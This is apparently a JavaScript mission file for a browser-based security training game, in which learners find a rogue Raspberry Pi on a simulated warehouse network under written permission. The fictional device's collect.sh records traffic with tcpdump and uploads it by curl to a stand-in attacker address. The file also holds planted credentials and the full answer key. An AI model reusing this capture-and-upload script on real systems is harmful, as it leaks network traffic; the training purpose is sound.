/* World 2, Mission 1: Recon (first lab: guided) */
CQ.addMission({
  id: 'w2-m1',
  world: 2,
  code: 'M1',
  level: 'Guided lab',
  title: 'Recon',
  xp: 200,
  minutes: 30,
  briefing: {
    from: 'Ops Lead Sam',
    lines: [
      'From now on you work on machines, not quizzes. You get a terminal, a goal and a written permission.',
      'After Monday, the director asked a simple question: what exactly is connected to our warehouse network? Nobody could answer.',
      'Find every device, find the one that does not belong, and get into it. Collect two [[flag|flags]] on the way as proof.',
      'The machines are a [[simulation]] inside your browser, but the commands work like the real ones. What you type here, you can type on Linux.'
    ]
  },
  steps: [
    {
      type: 'lab',
      title: 'Find what does not belong',
      intro: 'Type commands in the terminal. Type `help` to see your tools and `man nmap` to learn one. Several ways can work: only the answer counts.',
      lab: {
        scope: ['10.20.0.0/24'],
        start: { host: 'scan', user: 'analyst' },
        hosts: {
          scan: {
            hostname: 'hf-scan-01', dns: 'hf-scan-01.halcyon-freight.example', mac: '52:54:00:1c:20:10', gateway: '10.20.0.1',
            ifaces: [{ name: 'eth0', ip: '10.20.0.10/24' }],
            users: { analyst: { uid: 1000 } },
            files: [
              { path: '/home/analyst/authorisation.txt', owner: 'analyst', date: 'Mar 16 09:30', text:
                'HALCYON FREIGHT - WRITTEN PERMISSION TO TEST\n\nTester:   the security team (analyst)\nScope:    10.20.0.0/24 (warehouse network) and nothing else\nAllowed:  scanning, and logging in to devices found in scope\nNot allowed: any other network, deleting data, stopping services\nSigned:   Ops Lead Sam, 16 March 2026\n' },
              { path: '/home/analyst/inventory.txt', owner: 'analyst', date: 'Jan 12 14:05', text:
                '# Warehouse network, device list (7 devices)\n# address     name         what it is\n10.20.0.1     hf-gw-01     router\n10.20.0.10    hf-scan-01   security scanner (you)\n10.20.0.20    hf-fs-01     file server\n10.20.0.25    hf-web-01    intranet website\n10.20.0.40    hf-prn-01    label printer\n10.20.0.41    hf-prn-02    label printer (in repair, switched off)\n10.20.0.53    hf-dns-01    DNS server\n' },
              { path: '/usr/share/nmap/nmap-mac-prefixes', text:
                '# First half of a MAC address -> who made the network card (short extract)\n005056 VMware\n525400 QEMU virtual NIC\nB827EB Raspberry Pi Foundation\n' }
            ]
          },
          gw: { hostname: 'hf-gw-01', dns: 'hf-gw-01.halcyon-freight.example', mac: '52:54:00:1c:20:01', ifaces: [{ name: 'eth0', ip: '10.20.0.1/24' }],
            services: [{ port: 53, name: 'domain', version: 'dnsmasq 2.90' }, { port: 443, name: 'https', version: 'nginx', tls: true, http: { server: 'nginx', pages: { '/': '<h1>hf-gw-01 router login</h1>\n' } } }] },
          fs: { hostname: 'hf-fs-01', dns: 'hf-fs-01.halcyon-freight.example', mac: '52:54:00:1c:20:20', ifaces: [{ name: 'eth0', ip: '10.20.0.20/24' }],
            services: [{ port: 22, name: 'ssh', version: 'OpenSSH 9.2p1 Debian', banner: 'SSH-2.0-OpenSSH_9.2p1 Debian', ssh: true }, { port: 139, name: 'netbios-ssn', version: 'Samba smbd 4' }, { port: 445, name: 'netbios-ssn', version: 'Samba smbd 4' }] },
          web: { hostname: 'hf-web-01', dns: 'hf-web-01.halcyon-freight.example', mac: '52:54:00:1c:20:25', ifaces: [{ name: 'eth0', ip: '10.20.0.25/24' }],
            services: [{ port: 22, name: 'ssh', version: 'OpenSSH 9.2p1 Debian', banner: 'SSH-2.0-OpenSSH_9.2p1 Debian', ssh: true },
              { port: 80, name: 'http', version: 'nginx', http: { server: 'nginx', pages: { '/': '<h1>Halcyon Freight intranet</h1>\n<p>Canteen menu, shift plan, phone list.</p>\n' } } }] },
          prn: { hostname: 'hf-prn-01', dns: 'hf-prn-01.halcyon-freight.example', mac: '52:54:00:1c:20:40', ifaces: [{ name: 'eth0', ip: '10.20.0.40/24' }],
            services: [{ port: 80, name: 'http', version: 'label printer admin page', http: { server: 'printer', pages: { '/': '<h1>hf-prn-01</h1>\n<p>Status: ready. Labels left: 412</p>\n' } } }, { port: 9100, name: 'jetdirect' }] },
          prn2: { hostname: 'hf-prn-02', dns: 'hf-prn-02.halcyon-freight.example', up: false, mac: '52:54:00:1c:20:41', ifaces: [{ name: 'eth0', ip: '10.20.0.41/24' }] },
          dns: { hostname: 'hf-dns-01', dns: 'hf-dns-01.halcyon-freight.example', mac: '52:54:00:1c:20:53', ifaces: [{ name: 'eth0', ip: '10.20.0.53/24' }],
            services: [{ port: 53, name: 'domain', version: 'ISC BIND 9.18' }] },
          rogue: {
            hostname: 'sensor-hub', mac: 'b8:27:eb:4f:2a:91', gateway: '10.20.0.1',
            ifaces: [{ name: 'eth0', ip: '10.20.0.66/24' }],
            users: { svc: { uid: 1001, password: 'pallet-lamp-0314' }, root: { home: '/root', uid: 0 } },
            motd: 'sensor-hub (Debian GNU/Linux 12)\nLast login: Sat Mar 14 04:08:52 2026',
            services: [
              { port: 8080, name: 'http', version: 'SimpleHTTPServer 0.6 (Python 3.11.2)', http: { server: 'SimpleHTTP/0.6 Python/3.11.2', index: true, pages: {
                '/readme.txt': 'Temperature sensor hub. Please do not unplug.\n',
                '/setup/notes.txt': 'notes to self\n- plugged in behind the shelves, warehouse B\n- web page is only for copying files, TURN OFF LATER\n- login for ssh: svc / pallet-lamp-0314\n- moved ssh away from 22 so nobody sees it\n\nFLAG 1: CQ{turn_off_later_never_comes}\n'
              } } },
              { port: 50022, name: 'ssh', version: 'OpenSSH 9.2p1 Debian', banner: 'SSH-2.0-OpenSSH_9.2p1 Debian', ssh: true, top: false }
            ],
            files: [
              { path: '/home/svc/flag.txt', owner: 'svc', mode: '600', date: 'Mar 14 04:08', text: 'FLAG 2: CQ{small_box_big_problem}\n' },
              { path: '/home/svc/collect.sh', owner: 'svc', mode: '755', date: 'Mar 14 04:07', text:
                '#!/bin/sh\n# runs every 10 minutes: record network traffic, then send it out\nDEST=203.0.113.50\ntcpdump -i eth0 -G 540 -W 1 -w /home/svc/capture/latest.pcap\ncurl -T /home/svc/capture/latest.pcap http://$DEST/in/\n' },
              { path: '/home/svc/capture/latest.pcap', owner: 'svc', date: 'Mar 16 10:20', binary: true, size: 4831022 },
              { path: '/home/svc/web/readme.txt', owner: 'svc', date: 'Mar 14 04:07', text: 'Temperature sensor hub. Please do not unplug.\n' },
              { path: '/root', dir: true, owner: 'root', mode: '700' }
            ]
          }
        },
        objectives: [
          {
            title: 'Read your permission',
            text: 'Before touching anything, know your [[scope]]. Look at the files in your folder and read the permission. Which network may you scan?',
            learn: '`ls` lists files. `cat FILE` prints one. A network is written as address/number: this short form is called [[cidr|CIDR]].',
            answers: ['10.20.0.0/24'],
            why: '10.20.0.0/24 means every address from 10.20.0.0 to 10.20.0.255. Anything else is off limits, even if you can reach it.',
            hints: ['Type `ls`, then `cat` followed by the name of the permission file.', '`cat authorisation.txt`']
          },
          {
            title: 'Know where you stand',
            text: 'What is the [[ip-address|IP address]] of your own machine on this network?',
            learn: '`ip a` shows your network cards. `lo` is the machine talking to itself; `eth0` is the real cable. The [[mac-address|MAC address]] is on the link/ether line, the IP address on the inet line.',
            answers: ['10.20.0.10', '10.20.0.10/24'],
            why: '10.20.0.10. Its first three parts match the scope, so you sit inside the network you will scan.',
            hints: ['Run `ip a` and read the inet line under eth0.', '`ip a`: the answer is on the inet line of eth0.']
          },
          {
            title: 'Find the stranger',
            text: 'Do a [[host-discovery|host discovery]] of the whole network, then compare it with inventory.txt. Which address is NOT in the inventory?',
            learn: '`nmap -sn NETWORK` asks every address "are you there?" without touching ports. Compare addresses, not only the total.',
            answers: ['10.20.0.66'],
            why: '10.20.0.66. The trap: 7 devices answer and the inventory lists 7, so the totals match. One printer is switched off and one stranger took its place in the count. Also, it is the only one without a name.',
            hints: ['Scan the network from your permission with `nmap -sn` and the network. After that, read inventory.txt.', '`nmap -sn 10.20.0.0/24` then `cat inventory.txt`']
          },
          {
            title: 'Identify the hardware',
            text: 'Your machine has now talked to the stranger, so it knows its MAC address. Which kind of small computer is it?',
            learn: '`ip neigh` lists your neighbours with their MAC addresses. The first half of a MAC names the maker. nmap keeps the list in `/usr/share/nmap/nmap-mac-prefixes`, written without colons. `grep TEXT FILE` finds a line in a file.',
            answers: ['raspberry pi', 'raspberry pi foundation', 'raspberrypi', 'a raspberry pi'],
            why: 'B8:27:EB belongs to the Raspberry Pi Foundation: a cheap computer the size of a card, easy to hide behind a shelf. A MAC address can be faked, so treat this as a clue, not as proof.',
            hints: ['Find the MAC of 10.20.0.66 with `ip neigh`. Then search for its first six characters, without colons. No line for .66? Ping it first.', '`grep -i b827eb /usr/share/nmap/nmap-mac-prefixes`']
          },
          {
            title: 'Find the hidden door',
            text: 'Scan the stranger\'s [[port|ports]]. A normal scan shows one door, but there is a second one. On which port does [[ssh|SSH]] run?',
            learn: '`nmap TARGET` checks only the 1000 most common ports. `-p-` checks all 65535. Without `-sV`, nmap only guesses the service from the port number; `-sV` really asks.',
            answers: ['50022', '50022/tcp'],
            why: '50022. The normal scan missed it, and without -sV it only says "unknown". Moving a service to an unusual port hides it from lazy scans, not from careful ones.',
            hints: ['Scan every port, not only the common ones, and ask for versions.', '`nmap -p- -sV 10.20.0.66`']
          },
          {
            title: 'First flag',
            text: 'Port 8080 is a small website. Explore it and find FLAG 1.',
            learn: '`curl http://ADDRESS:PORT/` prints a web page. In a directory listing, names ending in / are folders: add them to the address to look inside.',
            flag: true,
            answers: ['CQ{turn_off_later_never_comes}'],
            why: 'Someone shared a whole folder "only for copying files" and forgot it, with a password inside. Forgotten test services are one of the most common ways in.',
            hints: ['Open the start page, then follow the folder you find, then the file inside it.', '`curl http://10.20.0.66:8080/setup/notes.txt`']
          },
          {
            title: 'Second flag',
            text: 'You have a user name, a password and a port. Your permission allows logging in to devices in scope. Get in and find FLAG 2.',
            learn: '`ssh -p PORT USER@ADDRESS` logs you in. The first time, SSH asks if you trust the machine: answer yes. The password stays invisible while you type. This is normal.',
            flag: true,
            answers: ['CQ{small_box_big_problem}'],
            reply: ['pallet-lamp-0314'],
            why: 'You are in. On a real job, every login like this goes into your report with the time.',
            hints: ['The user and password are in the notes you read. The port is the one from the hidden door.', '`ssh -p 50022 svc@10.20.0.66` then `cat flag.txt`']
          },
          {
            title: 'What was it doing?',
            text: 'Still on the stranger, look at the script in this folder. To which address does it send the recorded traffic?',
            learn: 'Read a script like a recipe: lines starting with `#` are comments, `NAME=value` stores a value, and `$NAME` uses it later.',
            answers: ['203.0.113.50'],
            why: '203.0.113.50: the same address that received the customer data on Monday. The attacker who opened Door B2 left this box behind to keep listening.',
            hints: ['List the files with `ls -l` and read the one ending in .sh.', '`cat collect.sh` and look at the line DEST=']
          }
        ]
      }
    },
    {
      type: 'logs',
      title: 'Prove how it got there',
      intro: 'A device needs an address to talk. It usually gets one from [[dhcp|DHCP]], and the router writes that down together with the [[switch-port|switch port]] it is plugged into. The stranger\'s MAC address is b8:27:eb:4f:2a:91.',
      source: 'hf-gw-01-dhcp.log',
      filters: ['LEASE', 'RENEW', 'b8:27:eb', 'WHB'],
      lines: [
        '2026-03-13 07:58:20 DHCP RENEW ip=10.20.0.40 mac=52:54:00:1c:20:40 name=hf-prn-01 port=WHA-03',
        '2026-03-13 08:01:12 DHCP RENEW ip=10.20.0.25 mac=52:54:00:1c:20:25 name=hf-web-01 port=SRV-02',
        '2026-03-13 11:26:47 DHCP RELEASE ip=10.20.0.41 mac=52:54:00:1c:20:41 name=hf-prn-02 port=WHB-09',
        '2026-03-13 20:01:13 DHCP RENEW ip=10.20.0.25 mac=52:54:00:1c:20:25 name=hf-web-01 port=SRV-02',
        '2026-03-14 04:06:31 DHCP LEASE ip=10.20.0.66 mac=b8:27:eb:4f:2a:91 name=sensor-hub port=WHB-14',
        '2026-03-14 07:58:21 DHCP RENEW ip=10.20.0.40 mac=52:54:00:1c:20:40 name=hf-prn-01 port=WHA-03',
        '2026-03-14 16:06:31 DHCP RENEW ip=10.20.0.66 mac=b8:27:eb:4f:2a:91 name=sensor-hub port=WHB-14',
        '2026-03-15 04:06:31 DHCP RENEW ip=10.20.0.66 mac=b8:27:eb:4f:2a:91 name=sensor-hub port=WHB-14',
        '2026-03-15 08:01:14 DHCP RENEW ip=10.20.0.25 mac=52:54:00:1c:20:25 name=hf-web-01 port=SRV-02',
        '2026-03-16 08:22:05 DHCP LEASE ip=10.20.0.10 mac=52:54:00:1c:20:10 name=hf-scan-01 port=SRV-07'
      ],
      puzzles: [
        {
          kind: 'pick',
          q: 'Select the line where the stranger joined the network for the first time.',
          line: 4,
          wrongHint: 'Filter for b8:27:eb. LEASE is a new address, RENEW only extends an old one.',
          why: 'Line 5: 04:06:31 on 14 March. In Mission 6 of World 1 you saw Door B2 open at 04:02:12 and close at 04:09:36. The box was plugged in while the door was open.'
        },
        {
          kind: 'type',
          q: 'Which switch port must be switched off to cut the stranger from the network?',
          answer: 'WHB-14',
          accept: ['port=WHB-14', 'WHB14'],
          wrongHint: 'Read the end of the stranger\'s line: the value after port=.',
          why: 'WHB-14, in warehouse B. Now the team knows where to walk to, and what to switch off first.'
        }
      ],
      hints: [
        'Click the b8:27:eb quick filter and look for LEASE.',
        'The stranger\'s first line ends with port=WHB-14.'
      ]
    },
    {
      type: 'choice',
      title: 'Report and defend',
      intro: 'You found a [[rogue-device|rogue device]]. Finish the job: contain it, explain it, and stop the next one.',
      questions: [
        {
          q: 'What do you do with the box first?',
          options: [
            { text: 'Unplug it, wipe the memory card, and reuse it as a sensor.', why: 'No. Wiping destroys the evidence: files, times and maybe fingerprints.' },
            { text: 'Switch off port WHB-14, then photograph and collect the box as evidence.', correct: true, why: 'Correct. It can no longer listen or send, and the evidence stays intact for the investigation.' },
            { text: 'Leave it running for some weeks to learn more about the attacker.', why: 'No. It keeps recording company traffic. Watching an attacker live is a decision for the incident lead, not a default.' }
          ]
        },
        {
          q: 'Seven devices in the list, seven on the network. Why was that not good news?',
          options: [
            { text: 'Because nmap always counts one device too many.', why: 'No. nmap was right: seven devices answered.' },
            { text: 'Because seven devices is too many for a network this size.', why: 'No. This network has room for 254 devices.' },
            { text: 'Because the totals matched while the devices did not.', correct: true, why: 'Correct. Always compare item by item. One known device was off, and one unknown device was on.' }
          ]
        },
        {
          q: 'Which control would stop an unknown box from getting a connection at all?',
          options: [
            { text: 'Network access control: a device must prove who it is before the port opens.', correct: true, why: 'Correct. [[nac|Network access control]], often with the 802.1X standard, keeps unknown devices out. Switching off unused ports helps too.' },
            { text: 'A longer Wi-Fi password, changed for all staff every month.', why: 'No. The box used a cable, not the Wi-Fi.' },
            { text: 'Moving every service on the network to an unusual port number.', why: 'No. You found such a port with one command. Hiding is not access control.' }
          ]
        },
        {
          q: 'A friend says: "Scan the network of my favourite cafe and tell me what you see!" What do you answer?',
          options: [
            { text: 'Yes, because scanning only looks and never breaks anything.', why: 'No. Scans can disturb systems, and doing it without permission can be a crime.' },
            { text: 'No, not without written permission from the owner of that network.', correct: true, why: 'Correct. Same tools, same commands: permission is what separates a security tester from an attacker. Practise on your own machines and on legal training sites.' },
            { text: 'Yes, as long as I scan slowly so that nobody notices it.', why: 'No. Being unnoticed does not make it allowed.' }
          ]
        }
      ],
      hints: [
        'Contain first, keep the evidence, then prevent.',
        'Think about what an unknown cable device needs before it can talk, and who is allowed to say yes to a scan.'
      ]
    }
  ],
  real: {
    guide: 'wsl',
    text: 'On your own Linux, run `ip a`, `ip neigh` and `nmap -sV localhost`. localhost is your own machine, so you may always scan it. Never scan a network that is not yours.'
  },
  debrief: {
    defended: [
      'You found a hidden device that had been recording warehouse traffic for two days, and the port to cut it off.',
      'You linked it to the open door on 14 March and to the address that took the customer data on Monday.'
    ],
    learned: [
      'Your first real method: scope, discover, identify, scan ports, look closer, get in, write it down.',
      '`nmap -sn` finds machines, `-p-` checks every port, `-sV` asks what really runs there. Defaults miss things.',
      '`curl`, `ssh`, `grep` and `ip neigh` are everyday tools for attackers and defenders alike.',
      'Defense: an inventory checked item by item, regular scans of your own network, unused ports off, [[nac|network access control]].'
    ]
  }
});
